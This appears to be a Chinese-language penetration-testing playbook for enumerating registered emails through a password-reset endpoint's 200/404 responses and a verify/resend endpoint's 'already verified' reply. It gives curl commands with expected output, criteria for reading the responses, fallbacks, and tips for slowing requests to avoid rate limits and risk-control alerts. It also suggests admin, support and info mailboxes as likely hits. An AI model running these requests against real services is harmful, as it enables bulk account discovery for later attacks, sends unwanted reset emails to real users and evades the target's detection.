# 邮箱存在性二态 oracle：/api/auth/reset 200/404 差分 + /api/auth/verify/resend 已验证态判定

## 前置条件
- 匿名可打（无 Cookie / Authorization / 验证码），实测无频控（未观察到 429/锁定/时延递增）。

## 请求 / 命令
# 通道 1：找回密码接口的存在性 oracle
# 已注册邮箱 → 200
curl -sk -X POST 'https://<HOST>/api/auth/reset' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<已注册邮箱>"}'
# → 200 {"message":"Email with reset instructions sent successfully"}

# 不存在邮箱 → 404
curl -sk -X POST 'https://<HOST>/api/auth/reset' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<随机不存在邮箱>"}'
# → 404 {"message":"User not found","statusCode":404}

# 通道 2：verify/resend 附加判定（是否已验证）
curl -sk -X POST 'https://<HOST>/api/auth/verify/resend' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<已注册邮箱>"}'
# 已存在且已验证 → 400 {"message":"Email is already verified","statusCode":400}

## 判据
- 通道 1：200=邮箱已注册（且会真实触发找回邮件），404 "User not found"=不存在 → 可批量枚举注册用户；
- 通道 2：400 "Email is already verified"=存在且已验证；若回显 resend 成功类消息=存在但未验证，可作为第二差异位。

## 失败时的常见原因
- 统一 200/统一 404：目标已做响应统一化，此 oracle 失效 → 换注册接口的 email_taken 类差分或时延差分；
- 429/账号锁定：说明有频控，改单线程低速（≥2s/条）；
- 注意：通道 1 每次命中会真实发出找回邮件，规模勿过大，避免惊动风控/骚扰真实用户。

## 高价值候选（实测有效模式）
运营邮箱几乎必存在：admin@<目标域>、support@<目标域>、info@<目标域> 优先试；再叠 p2p/交易用户名与 gmail 等常见邮箱组合。
